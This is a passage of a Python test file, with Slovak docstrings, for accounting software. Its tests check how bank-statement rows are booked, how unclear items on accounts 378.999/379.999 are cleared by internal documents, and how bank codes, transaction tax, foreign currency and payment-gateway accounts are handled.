    cells = lambda side: " ".join(str(c.value) for r in load_workbook(io.BytesIO(C.get(V + f"/export/saldo.xlsx?side={side}&date_to=2026-12-31").content)).active.iter_rows() for c in r)
    assert "379.999" not in cells("P") and "378.999" not in cells("R")


def test_unclear_row_is_cleared_by_an_internal_document_and_never_rewritten():
    """Hotovo keď 2: Vyjasniť vytvorí interný doklad s odkazom oboma smermi, riadok výpisu sa nezmení, položka sa uzavrie; to isté pre tri riadky naraz.
    Zaúčtovaný riadok sa neprepíše ani nezmaže, výpis sa po vyjasnení nevráti do návrhu a jeden riadok sa nevyjasní dvakrát."""
    import datetime as _dt
    from app import db
    cid, V = _bank_firm("Nevyjasnená dva s. r. o.")
    d = _load(V, [("2026-11-10", -120, "Dodávateľ", "platba"), ("2026-11-11", 80, "Odberateľ", "platba"), ("2026-11-12", -15.5, "Kaviareň", "karta"), ("2026-12-02", -9, "Trafika", "karta"), ("2026-12-03", 40, "", "vklad")])
    fp, fv = _bill(V, "FP", "Celkom iný dodávateľ", "F1001", 300, "2026-05-01"), _bill(V, "FV", "Celkom iný odberateľ", "2002", 500, "2026-05-01")
    _post(V, d["id"])
    E = C.get(V + f"/documents/{d['id']}").json()["entries"]
    full = lambda: db.q("SELECT id, date, md, d, amount, text, ref, partner_id, status, ver FROM entries WHERE doc_id=? ORDER BY id", (d["id"],))
    before = full()
    for bad in ({"md": "501"}, {"amount": 1}, {"date": "2026-11-09"}):
        r = C.patch(V + f"/entries/{E[0]['id']}", json=bad)
        assert r.status_code == 400 and "Vyjasniť" in r.json()["detail"], r.text
    assert C.delete(V + f"/entries/{E[0]['id']}").status_code == 400
    clear = lambda rows, **k: C.post(V + "/unclear/clear", json={"rows": rows, **k})
    assert clear([{"id": E[0]["id"], "account": "321"}]).status_code == 400 and clear([]).status_code == 400      # 321 bez položky, prázdny výber
    r = clear([{"id": E[0]["id"], "account": "321", "partner_id": fp["partner_id"], "ref": fp["vs"]}]).json()
    e = r["entries"][0]
    assert r["kind"] == "ID" and r["status"] == "posted" and r["date_issue"] == _dt.date.today().isoformat() and r["date_tax"] == "2026-11-10"
    assert (e["md"], e["d"], e["amount"], e["date"], e["ref"], e["ref_d"], e["clears_id"]) == ("321", "378.999", 120, "2026-11-10", fp["vs"], E[0]["ref"], E[0]["id"]) and not e["vat_code"]
    assert r["meta"]["clears"][0]["number"] == d["number"] and e["pair"]["doc_number"] == fp["number"] and e["clears_doc"] == d["id"]
    row = C.get(V + f"/documents/{d['id']}").json()["entries"][0]
    assert row["pair"] == {"state": "cleared", "docs": [{"doc_id": r["id"], "number": r["number"]}]} and not row["unclear"] and full() == before
    items = {(i["account"], i["ref"]): i["balance"] for i in C.get(V + "/reports/open-items").json()}
    assert ("378.999", E[0]["ref"]) not in items and items[("321", fp["vs"])] == -180
    assert clear([{"id": E[0]["id"], "account": "548"}]).status_code == 400                        # druhýkrát nie
    # tri riadky naraz: úhrada vystavenej faktúry, náklad bez dokladu (nedaňový), spoločník; jeden interný doklad, každý riadok k svojmu dňu
    r3 = clear([{"id": E[1]["id"], "account": "311", "partner_id": fv["partner_id"], "ref": fv["vs"]}, {"id": E[2]["id"], "account": "548", "nontax": True}, {"id": E[3]["id"], "account": "355"}]).json()
    got = [(x["md"], x["d"], x["amount"], x["date"], x["pp"]) for x in r3["entries"]]
    assert got == [("379.999", "311", 80, "2026-11-11", 0), ("548", "378.999", 15.5, "2026-11-12", 15.5), ("355", "378.999", 9, "2026-12-02", 0)] and r3["date_tax"] == "2026-12-02"
    assert [i["ref"] for i in C.get(V + "/reports/open-items").json() if i.get("unclear")] == [E[4]["ref"]] and full() == before
    assert {i["ref"]: i["balance"] for i in C.get(V + "/reports/open-items").json() if i["account"] == "311"} == {fv["vs"]: 420}
    # späť: výpis sa do návrhu nevráti, kým je niečo vyjasnené; po vrátení interného dokladu je riadok znova otvorený
    u = C.post(V + f"/documents/{d['id']}/unpost")
    assert u.status_code == 400 and r["number"] in u.json()["detail"]
    assert C.post(V + f"/documents/{r3['id']}/unpost").status_code == 200 and len(C.get(V + "/unclear").json()["rows"]) == 4
    assert C.post(V + f"/documents/{r3['id']}/post").json()["status"] == "posted" and len(C.get(V + "/unclear").json()["rows"]) == 1
    assert C.post(V + f"/documents/{r3['id']}/copy").status_code == 400
    ck = {c["code"]: c["level"] for c in C.get(V + "/checks/2026-11").json()["checks"]}
    assert ck["unclear"] == "ok" and ck["open_items"] == "ok"
    log = db.q("SELECT action, actor, ts FROM audit WHERE company_id=? AND obj='document' AND obj_id=? ORDER BY id", (cid, r["id"]))
    assert {"create", "post", "clear"} <= {x["action"] for x in log} and all(x["ts"] for x in log)


def test_unclear_clearing_date_follows_the_lock_and_the_open_year():
    """Dátum účtovného prípadu: deň riadka, keď je otvorený; inak prvý otvorený deň, nikdy do ďalšieho roka, kým je rok riadka otvorený; účtovník ho smie zmeniť."""
    from app import unclear
    cid, V = _bank_firm("Nevyjasnená dátum s. r. o.")
    d = _load(V, [("2026-10-05", -10, "A", "x"), ("2026-10-06", -20, "B", "x"), ("2026-10-07", -30, "C", "x")])
    E = _post(V, d["id"])["entries"]
    clear = lambda e, **k: C.post(V + "/unclear/clear", json={"rows": [{"id": e["id"], "account": "548"}], **k})
    assert C.patch(f"/api/v1/c/{cid}", json={"locked_until": "2026-10-31"}).status_code == 200
    assert clear(E[0]).json()["date_tax"] == "2026-11-01"
    assert clear(E[1], date="2026-12-15").json()["date_tax"] == "2026-12-15" and clear(E[2], date="2026-10-01").status_code == 400
    assert C.patch(f"/api/v1/c/{cid}", json={"locked_until": "2026-12-31"}).status_code == 200
    r = clear(E[2]); assert r.status_code == 400 and "nie je uzavretý" in r.json()["detail"]
    assert unclear.clear_date(cid, "2027-01-05") == "2027-01-05"


def test_invoice_after_the_statement_brings_a_ready_clearing_proposal():
    """Hotovo keď 3: faktúra, ktorá príde po zaúčtovaní výpisu, prinesie hotový návrh interného dokladu; schválením sa položka uzavrie. Návrh zmizne, keď sa
    faktúra vráti do návrhu. Sporné zhody program nenavrhne, zhoda len podľa sumy sa hromadne neschváli."""
    cid, V = _bank_firm("Nevyjasnená tri s. r. o.")
    d = _load(V, [("2026-12-10", -55.2, "Obchod Alfa Trnava", "platba kartou"), ("2026-12-11", -300, "", "faktura 20260077"), ("2026-12-12", 990, "Zákazník", "", {"vs": "880011"}),
                  ("2026-12-13", -44, "", "karta"), ("2026-12-14", -70, "", "karta"), ("2026-12-15", -70, "", "karta")])
    _post(V, d["id"])
    prop = lambda: {r["ref"].split("/")[1]: r["proposal"] for r in C.get(V + "/unclear").json()["rows"]}
    assert not any(prop().values())
    a = _bill(V, "FP", "Alfa, s. r. o.", "A-15", 55.2, "2026-12-09")
    p = prop(); assert p["1"] and not any(v for k, v in p.items() if k != "1")
    pid = p["1"]["doc_id"]; doc = C.get(V + f"/documents/{pid}").json()
    assert doc["status"] == "proposed" and doc["source"] == "clear" and doc["entries"][0]["md"] == "321" and doc["entries"][0]["ref"] == a["vs"] and a["number"] in doc["ai_note"]
    assert C.get(V + "/unclear").json()["rows"][0]["status"] == "posted" and len(C.get(V + "/unclear").json()["rows"]) == 6      # návrh ešte nič nevyjasnil
    C.post(V + f"/documents/{a['id']}/unpost")
    assert not any(prop().values()) and C.get(V + f"/documents/{pid}").status_code == 404
    C.post(V + f"/documents/{a['id']}/post"); pid = prop()["1"]["doc_id"]
    assert C.post(V + f"/documents/{pid}/post").json()["status"] == "posted" and "1" not in prop()
    assert not [i for i in C.get(V + "/reports/open-items").json() if i["ref"] in (a["vs"], f"{d['number']}/1")]
    _bill(V, "FP", "Hocikto", "20260077", 300); _bill(V, "FV", "Kupujúci", "880011", 990)              # číslo v texte, VS banky
    p = prop(); assert p["2"] and p["3"]
    _bill(V, "FP", "Úplne iný", "Z9", 44, "2026-12-13")                                               # len suma a blízky dátum: návrh s výhradou
    p = prop(); weak = C.get(V + f"/documents/{p['4']['doc_id']}").json()
    assert "len sumou - over" in weak["ai_note"] and weak["ai_conf"] < 0.85
    res = C.post(V + "/documents-bulk/post", json={"all": True}).json()
    assert weak["number"] in [s["number"] for s in res["skipped"]] and p["2"]["number"] in res["posted"]
    _bill(V, "FP", "Ďalší", "Z10", 70, "2026-12-14")                                                  # dve rovnaké platby: rozhodne účtovník
    p = prop(); assert not p["5"] and not p["6"]
    # rozhodnutie účtovníka nahradí návrh programu
    row4 = next(r for r in C.get(V + "/unclear").json()["rows"] if r["ref"].endswith("/4"))
    assert C.post(V + "/unclear/clear", json={"rows": [{"id": row4["id"], "account": "355"}]}).json()["status"] == "posted"
    assert C.get(V + f"/documents/{weak['id']}").status_code == 404


def test_unclear_money_returned_by_the_bank_and_rows_typed_in_the_journal():
    """Vrátená platba na ďalšom výpise uzavrie pôvodný riadok (221 / 378.999, 379.999 / 221). Riadok proti účtu nevyjasnených napísaný v denníku musí
    niesť symbol otvoreného riadka; zámena účtu na výpise vráti VS banky."""
    cid, V = _bank_firm("Nevyjasnená späť s. r. o.")
    a = _load(V, [("2026-12-01", -60, "Obchod", "karta"), ("2026-12-02", 35, "Omyl", "zlá platba", {"vs": "123456"})]); _post(V, a["id"])
    b = _load(V, [("2026-12-05", 60, "Obchod", "vrátenie"), ("2026-12-06", -35, "Omyl", "vrátenie", {"vs": "555"})], 2)
    e1, e2 = b["entries"]
    k = e1["pair"]["candidates"][0]; assert k["account"] == "378.999" and k["clears_id"] and e1["pair"]["side"] == "d"
    x = C.patch(V + f"/entries/{e1['id']}", json={"d": k["account"], "clears_id": k["clears_id"], "ref": k["ref"], "partner_id": None}).json()
    assert x["clears_id"] == k["clears_id"] and x["ref"] == f"{a['number']}/1"
    y = C.patch(V + f"/entries/{e2['id']}", json={"md": "548"}).json(); assert y["ref"] == "555" and y["md"] == "548"      # VS banky je späť
    y = C.patch(V + f"/entries/{e2['id']}", json={"md": "378.999"}).json(); assert y["ref"] == f"{b['number']}/2" and y["bank_vs"] == "555"
    k = next(q for q in C.get(V + f"/documents/{b['id']}").json()["entries"] if q["id"] == e2["id"])["pair"]["candidates"][0]; assert k["account"] == "379.999"
    C.patch(V + f"/entries/{e2['id']}", json={"md": "379.999", "clears_id": k["clears_id"], "ref": k["ref"]})
    assert C.post(V + f"/documents/{b['id']}/post", json={"force": True}).json()["status"] == "posted" and not C.get(V + "/unclear").json()["rows"]
    assert not [i for i in C.get(V + "/reports/open-items").json()]
    c = _load(V, [("2026-12-08", -12, "Z", "z")], 3); _post(V, c["id"])
    J = lambda **k: C.post(V + "/entries", json={"date": "2026-12-09", "md": "548", "d": "378.999", "amount": 12, "text": "ručne", **k})
    assert J().status_code == 400 and J(ref="nič").status_code == 400 and J(ref=f"{c['number']}/1", amount=20).status_code == 400
    assert J(ref=f"{c['number']}/1").status_code == 200 and not C.get(V + "/unclear").json()["rows"]


def test_unclear_rows_in_a_foreign_currency():
    """Devízový výpis: nevyjasnený riadok nesie menu, nepreceňuje sa a pri vyjasnení vznikne kurzový rozdiel na faktúre, nie na 378.999."""
    from app import db, fx
    cid, V = _bank_firm("Nevyjasnená mena s. r. o."); usd = "SK4511000000002900008888"
    for day, r in (("2026-11-09", 1.25), ("2026-11-19", 1.10), ("2026-12-31", 1.0)):
        C.post("/api/v1/fx/rates", json={"date": day, "currency": "USD", "rate": r})
    assert C.post(V + "/bank-accounts", json={"iban": usd, "account": "221.2", "currency": "USD"}).status_code == 200
    p = C.post(V + "/partners", json={"name": "Dodávateľ USD"}).json()["id"]
    d = _load(V, [("2026-11-20", -500, "Kto vie", "payment")], 1, iban=usd, ccy="USD"); _post(V, d["id"])
    e = d["entries"][0]; assert e["md"] == "378.999" and e["amount"] == 454.55 and e["fc_amount"] == 500
    assert not [x for x in fx.open_positions(cid, "2026-12-31") if x["account"] == "378.999"]
    C.post(V + "/entries", json={"date": "2026-11-10", "md": "518", "d": "321", "currency": "USD", "fc_amount": 500, "partner_id": p, "ref": "77001", "text": "služby"})
    r = C.post(V + "/unclear/clear", json={"rows": [{"id": e["id"], "account": "321", "partner_id": p, "ref": "77001"}]}).json()
    got = sorted((x["md"], x["d"], x["amount"]) for x in r["entries"])
    assert got == [("321", "378.999", 454.55), ("563", "321", 54.55)], got
    assert not C.get(V + "/reports/open-items").json()


def test_drafts_on_395_move_once_and_posted_rows_stay():
    """Prechod zo staršej verzie: návrhy na 395 idú pri štarte na 378.999 a 379.999 s vlastným symbolom, zaúčtované riadky ostanú a ukáže ich kontrola."""
    from app import db, unclear
    cid, V = _bank_firm("Prechod z 395 s. r. o.")
    a = _load(V, [("2026-12-01", -10, "A", "x", {"vs": "900100"}), ("2026-12-02", 20, "B", "x")]); b = _load(V, [("2026-12-03", -30, "C", "x")], 2)
    for d in (a, b):
        db.run("UPDATE entries SET md='395', ref=bank_vs, bank_vs=NULL WHERE doc_id=? AND md='378.999'", (d["id"],)); db.run("UPDATE entries SET d='395', ref=bank_vs WHERE doc_id=? AND d='379.999'", (d["id"],))
    db.run("UPDATE entries SET status='posted' WHERE doc_id=?", (b["id"],)); db.run("UPDATE documents SET status='posted' WHERE id=?", (b["id"],)); db.commit()
    assert unclear.migrate() == 2 and unclear.migrate() == 0
    E = C.get(V + f"/documents/{a['id']}").json()["entries"]
    assert [(e["md"], e["d"], e["ref"], e["bank_vs"]) for e in E] == [("378.999", "221", f"{a['number']}/1", "900100"), ("221", "379.999", f"{a['number']}/2", None)]
    assert C.get(V + f"/documents/{b['id']}").json()["entries"][0]["md"] == "395"
    assert {c["code"]: c["level"] for c in C.get(V + "/checks/2026-12").json()["checks"]}["zero_395"] == "warn"


def test_bank_codes_decide_tax_fee_card_cash_and_interest():
    """Hotovo keď 5: kód dane bez textu ide na 538, ten istý kód s textom poplatku na 568. Ostatné kódy: karta, hotovosť, úrok, poplatok, vlastný účet; VS z platby
    kartou sa na párovanie nepoužije; banka bez kódov sa pozná podľa textu."""
    cid, V = _bank_firm("Kódy banky s. r. o.")
    own2 = _uiban(29990001); C.post(V + "/bank-accounts", json={"iban": own2, "account": "221.2"})
    _bill(V, "FP", "Obchod s konštantným symbolom", "1111", 33, "2026-12-01")
    rows = [("2026-12-01", -1000, "Dodávateľ", "faktúra", {"iban": _uiban(29990002)}), ("2026-12-01", -4, "", "", {"code": "40000605000"}),                        # 0,4 % z 1000
            ("2026-12-01", -5, "", "Poplatok za vedenie účtu", {"code": "40000605000"}), ("2026-12-02", -3.21, "", "", {"code": "40000605000"}),          # bez textu a bez platby: over
            ("2026-12-02", -0.4, "", "", {"code": "90000801100"}), ("2026-12-02", 0.4, "", "", {"code": "90000801101"}), ("2026-12-02", -2, "", "Poplatok za zmenu", {"code": "90000801100"}),
            ("2026-12-03", -33, "OBCHOD S KONŠTANTNÝM SYMBOLOM", "", {"code": "30000201000", "vs": "1111"}), ("2026-12-03", -12, "KAVIAREN", "", {"code": "30000201000", "vs": "1111"}),
            ("2026-12-04", 12, "KAVIAREN", "", {"code": "30000201000"}), ("2026-12-04", -200, "", "", {"code": "30000101001"}), ("2026-12-05", 1.5, "", "", {"code": "90000201100"}),
            ("2026-12-05", -7, "", "", {"code": "90000201100"}), ("2026-12-06", -500, "Vlastný druhý", "prevod", {"iban": own2}), ("2026-12-06", -2.5, "", "Transakčná daň 12/2026"),
            ("2026-12-07", -9, "SHOP", "Platba kartou 1234"), ("2026-12-07", -0.8, "", "mesačné", {"code": "40000301000"})]
    d = _load(V, rows)
    got = [(e["amount"], e["md"] if e["md"] != "221" else e["d"], e["md"] != "221", e["bank_kind"]) for e in d["entries"]]
    assert got == [(1000, "378.999", True, None), (4, "538", True, "tax"), (5, "568", True, "fee"), (3.21, "568", True, "check"), (0.4, "538", True, "tax"), (0.4, "538", False, "tax"), (2, "568", True, "fee"),
                   (33, "321", True, "pair"), (12, "378.999", True, "card"), (12, "379.999", False, "cardback"), (200, "261", True, "cash"), (1.5, "662", False, "interest"),
                   (7, "562", True, "interest"), (500, "261", True, "own"), (2.5, "538", True, "tax"), (9, "378.999", True, "card"), (0.8, "568", True, "fee")], got
    assert d["entries"][8]["bank_vs"] is None and d["groups"]["todo"] == 17
    # daň z viacerých platieb spolu a najvyššia suma 40 eur
    e = _load(V, [("2026-12-10", -1000, "A", "x"), ("2026-12-10", -500, "B", "y"), ("2026-12-10", -6, "", "", {"code": "40000605000"}), ("2026-12-11", -50000, "C", "z"), ("2026-12-11", -40, "", "", {"code": "40000605000"})], 2)["entries"]
    assert [x["bank_kind"] for x in e] == [None, None, "tax", None, "tax"]


def _uiban(n, bank="1100"):
    b = f"{bank}{n:016d}"
    return f"SK{98 - int(b + '282000') % 97:02d}{b}"


def test_group_approval_posts_and_a_new_account_waits_for_confirmation():
    """Hotovo keď 7: skupina na účte, ktorý firma ešte nepoužila, sa skupinovým schválením nezaúčtuje; po jednom potvrdení áno. Po poslednom riadku sa výpis
    zaúčtuje sám, daň je jeden riadok za mesiac s rozpisom pri výpise, riadky a výpis majú stále jeden stav."""
    from app import db
    cid, V = _bank_firm("Skupiny výpisu s. r. o.")
    a, b = _bill(V, "FP", "Dodávateľ párový, s. r. o.", "9001", 150), _bill(V, "FP", "Dodávateľ druhý, s. r. o.", "9002", 70)
    rows = [("2026-11-28", -1.2, "", "", {"code": "90000801100"}), ("2026-11-30", -0.8, "", "", {"code": "90000801100"}), ("2026-12-01", -0.5, "", "", {"code": "90000801100"}),
            ("2026-12-01", -6, "", "poplatok", {"code": "40000601000"}), ("2026-12-02", -20, "PEKAREN", "", {"code": "30000201000"}), ("2026-12-02", -30, "DROGERIA", "", {"code": "30000201000"}),
            ("2026-12-03", -150, "Dodávateľ párový", "", {"vs": "9001"}), ("2026-12-04", -70, "Dodávateľ druhý s.r.o.", "bez symbolu"), ("2026-12-05", -99, "Nikto", "neznáme")]
    d = _load(V, rows); G = lambda x: {g["key"]: g for g in x["groups"]["groups"]}; u = V + f"/documents/{d['id']}/rows/"
    g = G(d); assert set(g) == {"tax|538|1", "fee|568|1", "card|378.999|1"} and g["tax|538|1"]["count"] == 3 and g["tax|538|1"]["sum"] == 2.5 and g["tax|538|1"]["new"] and not g["card|378.999|1"]["new"]
    assert len(d["groups"]["pairs"]) == 1 and len(d["groups"]["singles"]) == 1 and len(d["groups"]["done"]) == 1 and d["groups"]["todo"] == 8       # VS a presná suma je hotová sama
    ap = lambda ids, mode="group", **k: C.post(u + "approve", json={"ids": ids, "mode": mode, **k})
    r = ap(g["tax|538|1"]["ids"]); assert r.status_code == 400 and "538" in r.json()["detail"] and C.get(V + f"/documents/{d['id']}").json()["groups"]["todo"] == 8
    assert C.post(u + "confirm-account", json={"account": "999"}).status_code == 400
    x = C.post(u + "confirm-account", json={"account": "538"}).json(); assert not G(x)["tax|538|1"]["new"] and G(x)["fee|568|1"]["new"]
    x = ap(g["tax|538|1"]["ids"]).json(); assert x["approved"] == 3 and not x["posted"] and x["status"] == "proposed" and x["groups"]["todo"] == 5
    assert {e["status"] for e in x["entries"]} == {"draft"}                                        # výpis a riadky majú jeden stav
    assert {c["code"]: c["level"] for c in C.get(V + "/checks/2026-12").json()["checks"]}["doc_state"] == "ok"
    C.post(u + "confirm-account", json={"account": "568"}); ap(g["fee|568|1"]["ids"])
    ids = g["card|378.999|1"]["ids"]; x = ap(ids[:1]).json(); assert G(x)["card|378.999|1"]["count"] == 1        # jeden riadok sa zo skupiny vybral
    # vybraný riadok účtovník prepíše: do skupiny už nepatrí, schváli sa sám; zmena schváleného riadka schválenie zruší
    C.patch(V + f"/entries/{ids[1]}", json={"md": "501"}); x = C.get(V + f"/documents/{d['id']}").json(); assert ids[1] in x["groups"]["singles"]
    ap([ids[1]], "one"); C.patch(V + f"/entries/{ids[1]}", json={"md": "548"}); assert ids[1] in C.get(V + f"/documents/{d['id']}").json()["groups"]["singles"]
    ap([ids[1]], "one"); assert ap([ids[1]], "one", off=True).json()["groups"]["todo"] == 3
    ap([ids[1]], "one"); x = ap(d["groups"]["pairs"], "pairs").json(); assert not x["posted"] and x["groups"]["todo"] == 1
    x = ap(d["groups"]["singles"], "one").json(); assert x["posted"] and x["status"] == "posted" and {e["status"] for e in x["entries"]} == {"posted"}
    tax = [(e["date"], e["amount"], e["md"]) for e in x["entries"] if e["md"] == "538"]
    assert tax == [("2026-11-30", 2.0, "538"), ("2026-12-01", 0.5, "538")] and [t["amount"] for t in x["meta"]["tax_rows"]] == [1.2, 0.8]
    assert not [i for i in C.get(V + "/reports/open-items").json() if i["account"] == "321"] and len(C.get(V + "/unclear").json()["rows"]) == 2
    log = [r["action"] for r in db.q("SELECT action FROM audit WHERE company_id=? AND obj='document' AND obj_id=?", (cid, d["id"]))]
    assert log.count("approve-rows") == 8 and "sum-rows" in log and "post" in log
    # druhý výpis: účty sú známe, skupina sa schváli hneď; len samé jasné návrhy sa tlačidlom zaúčtujú bez otázky
    d2 = _load(V, [("2026-12-10", -1, "", "", {"code": "90000801100"}), ("2026-12-10", -6, "", "poplatok", {"code": "40000601000"})], 2)
    assert not any(q["new"] for q in d2["groups"]["groups"]) and C.post(V + f"/documents/{d2['id']}/post").json()["status"] == "posted"
    d3 = _load(V, [("2026-12-11", -41, "", "", {"code": "90000801100"}), ("2026-12-11", -6000, "", "poplatok", {"code": "40000601000"}), ("2026-12-12", -6, "", "poplatok", {"code": "40000601000"}), ("2026-12-12", -6, "", "poplatok", {"code": "40000601000"})], 3)
    assert "40,00" in G(d3)["tax|538|1"]["warn"] and (d3["groups"]["groups"][1]["warn"] == "" or "obvykle" in d3["groups"]["groups"][1]["warn"])


def test_statement_posted_before_everything_is_approved():
    """Zaúčtovať výpis skôr: jasné návrhy idú na navrhnuté účty, riadky bez účtu a nepotvrdené páry na 378.999 a 379.999; otázka uvedie počty a sumy. Pár, ktorý účtovník
    nepotvrdil, sa po zaúčtovaní ponúkne ako hotový návrh vyjasnenia. Hromadné schválenie dokladov taký výpis preskočí."""
    cid, V = _bank_firm("Výpis skôr s. r. o.")
    a = _bill(V, "FP", "Dodávateľ párový, s. r. o.", "9101", 150); _bill(V, "FV", "Odberateľ známy, s. r. o.", "9102", 80)
    d = _load(V, [("2026-12-04", -150, "Dodávateľ párový s.r.o.", "bez symbolu"), ("2026-12-05", -99, "Nikto", "neznáme"), ("2026-12-05", 40, "Niekto", "neznáme"), ("2026-12-06", -6, "", "poplatok", {"code": "40000601000"})])
    res = C.post(V + "/documents-bulk/post", json={"ids": [d["id"]]}).json(); assert not res["posted"] and "nepotvrdené páry: 1" in res["skipped"][0]["reason"]
    q = C.post(V + f"/documents/{d['id']}/post").json()["needs_confirm"]
    assert "2 v sume 249,00 na 378.999 a 1 v sume 40,00 na 379.999. Z toho nepotvrdené páry: 1." in q and "účty: 1 v sume 6,00." in q and "ešte nepoužila: 568." in q
    x = C.post(V + f"/documents/{d['id']}/post", json={"force": True}).json()
    assert x["status"] == "posted" and [(e["md"], e["d"]) for e in x["entries"]] == [("378.999", "221"), ("378.999", "221"), ("221", "379.999"), ("568", "221")]
    U = C.get(V + "/unclear").json()["rows"]; assert [bool(r["proposal"]) for r in U] == [True, False, False]
    p = C.get(V + f"/documents/{U[0]['proposal']['doc_id']}").json(); assert p["entries"][0]["md"] == "321" and p["entries"][0]["ref"] == a["vs"]
    # bez nepotvrdených párov a s použitými účtami ide výpis hromadne, nevyjasnené riadky ostanú počítané
    e = _load(V, [("2026-12-07", -1, "", "poplatok", {"code": "40000601000"}), ("2026-12-08", -5, "Nikto", "neznáme")], 2)
    assert C.post(V + "/documents-bulk/post", json={"ids": [e["id"]]}).json()["posted"] == [e["number"]] and len(C.get(V + "/unclear").json()["rows"]) == 4


def test_payment_of_the_transaction_tax_is_proposed_on_345():
    """Hotovo keď 6: daň vypočítaná mimo programu sa zaúčtuje interným dokladom 538 / 345 a platba na účet s predčíslím 501403 sa na výpise navrhne na 345."""
    from app import taxacct
    pre = taxacct.prefixes("2026-12-31")["dft"][0]; assert int(pre) == 501403
    ib = taxacct.iban(pre, "8000000007")
    for payer in (0, 1):
        cid, V = _bank_firm(f"Daň mimo {payer} s. r. o.", vat_payer=payer)
        C.post(V + "/entries", json={"date": "2026-11-30", "md": "538", "d": "345", "amount": 12.34, "text": "Daň z finančných transakcií 11/2026"})
        d = _load(V, [("2026-12-28", -12.34, "Finančné riaditeľstvo SR", "daň z finančných transakcií", {"iban": ib, "vs": "1100112026"}), ("2026-12-28", -50, "Finančné riaditeľstvo SR", "", {"iban": taxacct.iban(taxacct.prefixes()["dmv"][0], "8000000007")})])
        assert [(e["md"], e["d"], e["bank_kind"]) for e in d["entries"]] == [("345", "221", "office")] * 2
        assert [(g["account"], g["count"], g["new"]) for g in d["groups"]["groups"]] == [("345", 2, False)]


def test_providers_have_the_same_account_in_every_company():
    """Hotovo keď 8 a 4: prvá výplata SumUp založí 315.104 v dvoch rôznych firmách, nikdy iné číslo; účet je nový, skupina čaká na potvrdenie. Zostatok 315.1xx nie je
    klientovi dlžník, v saldokonte je jeden riadok za poskytovateľa a kontrola pri ňom nepýta partnera a VS."""
    from app import providers
    nums = [q["account"] for q in providers.ALL]; assert len(set(nums)) == len(nums) == 29 and all(n.startswith("315.1") for n in nums)
    want = {"SumUp Payments Ltd": "315.104", "GOPAY s.r.o.": "315.102", "Stripe Technology Europe": "315.103", "Global Payments Europe": "315.105", "Packeta Slovakia": "315.131", "Booking.com B.V.": "315.153", "Wolt Slovensko": "315.151",
            "WORLDLINE": "315.199", "Slovenská pošta, a.s.": "315.135", "Edenred Slovakia": "315.171", "TatraPay": "315.101"}
    for n in (1, 2):
        cid, V = _bank_firm(f"Terminál {n} s. r. o.")
        assert not [a for a in C.get(V + "/lookups").json()["accounts"] if a["number"].startswith("315.")]
        d = _load(V, [("2026-12-03", 96.5, "SumUp Payments Ltd", f"SUMUP PID {n}234567 PAYOUT 021226", {"vs": "20261202"})])
        e, g = d["entries"][0], d["groups"]["groups"][0]
        assert (e["md"], e["d"], e["bank_kind"]) == ("221", "315.104", "gateway") and f"{n}234567" in e["bank_why"] and g["new"] and g["account"] == "315.104" and g["title"].startswith("SumUp") and not g["warn"]
        assert C.post(V + f"/documents/{d['id']}/rows/approve", json={"ids": g["ids"], "mode": "group"}).status_code == 400
        C.post(V + f"/documents/{d['id']}/rows/confirm-account", json={"account": "315.104"})
        assert C.post(V + f"/documents/{d['id']}/rows/approve", json={"ids": g["ids"], "mode": "group"}).json()["posted"]
        d = _load(V, [("2026-12-04", 50, who, "") for who in want], 2); assert [x["d"] for x in d["entries"]] == list(want.values())
        assert not next(g for g in d["groups"]["groups"] if g["account"] == "315.104")["new"]        # druhá výplata: účet je známy
        C.delete(V + f"/documents/{d['id']}")
    # nákupy cez tie isté mená nie sú výplaty
    d = _load(V, [("2026-12-05", -30, "BOLT.EU", "", {"code": "30000201000"}), ("2026-12-05", -99, "Booking.com B.V.", "rezervácia"), ("2026-12-05", 12, "SUMUP *KAVIAREN", "", {"code": "30000201000"})], 3)
    assert [(x["md"], x["d"]) for x in d["entries"]] == [("378.999", "221"), ("378.999", "221"), ("221", "379.999")]
    # zostatok pri bráne: tržby kartou 100 na MD, výplata 96,50 a poplatok 3,50
    C.post(V + "/entries", json={"date": "2026-12-02", "md": "315.104", "d": "211", "amount": 200, "text": "tržby kartou"})
    items = [i for i in C.get(V + "/reports/open-items").json() if i["account"] == "315.104"]
    assert len(items) == 1 and items[0]["gateway"] and items[0]["balance"] == 103.5 and items[0]["partner"] == "SumUp"
    assert not C.get(V + "/client/payments").json()["receivables"] and C.get(V + "/client/summary").status_code == 200
    ck = {c["code"]: c["level"] for c in C.get(V + "/checks/2026-12").json()["checks"]}; assert ck["open_items"] == "ok"
    # platba zákazníka cez bránu: 315.x / 311 potrebuje partnera a VS na strane 311
    fv = _bill(V, "FV", "Zákazník brány", "3301", 40); C.post(V + "/entries", json={"date": "2026-12-06", "md": "315.104", "d": "311", "amount": 40, "partner_id": fv["partner_id"], "ref": fv["vs"], "text": "platba cez bránu"})
    assert not [i for i in C.get(V + "/reports/open-items").json() if i["account"] == "311"]


def test_account_number_of_a_provider_used_for_something_else_waits_for_the_accountant():
    """Firma mala 315.104 založený na niečo iné: program ho nepovažuje za účet poskytovateľa, kým ho účtovník na výpise nepotvrdí."""
    from app import db
    cid, V = _bank_firm("Iný význam s. r. o.")
    db.run("INSERT INTO accounts(company_id, number, name) VALUES (?,?,?)", (cid, "315.104", "Kaucie")); db.commit()
    p = C.post(V + "/partners", json={"name": "Dlžník kaucie"}).json()["id"]
    C.post(V + "/entries", json={"date": "2026-12-01", "md": "315.104", "d": "211", "amount": 10, "partner_id": p, "ref": "5"})
    i = [x for x in C.get(V + "/reports/open-items").json() if x["account"] == "315.104"]; assert i[0]["partner"] == "Dlžník kaucie" and not i[0].get("gateway")
    d = _load(V, [("2026-12-03", 20, "SumUp", "payout")]); assert d["groups"]["groups"][0]["new"] and "Kaucie" in d["groups"]["groups"][0]["account_name"]


def test_gross_and_fee_in_the_payment_text_are_split():
    """P3: hrubá suma a poplatok v texte (SKPAY): 221 / 315.106 vyplatená suma a 568 / 315.106 poplatok; keď nesedia, program sa pýta. Poplatky sú v denníku jeden riadok za mesiac."""
    cid, V = _bank_firm("Rozpis v texte s. r. o.")
    d = _load(V, [("2026-12-03", 98.8, "SKPAY", "HS:100.00 P:1.20 T:991 ID:5 BID:7"), ("2026-12-04", 1185.4, "SKPAY", "HS 1 200,00 P 14,60 T 991"), ("2026-12-05", 50, "SKPAY", "HS:60.00 P:1.00")])
    got = [(e["md"], e["d"], e["amount"], e["bank_kind"]) for e in d["entries"]]
    assert got == [("221", "315.106", 98.8, "gateway"), ("568", "315.106", 1.2, "gwfee"), ("221", "315.106", 1185.4, "gateway"), ("568", "315.106", 14.6, "gwfee"), ("221", "315.106", 50, "check")]
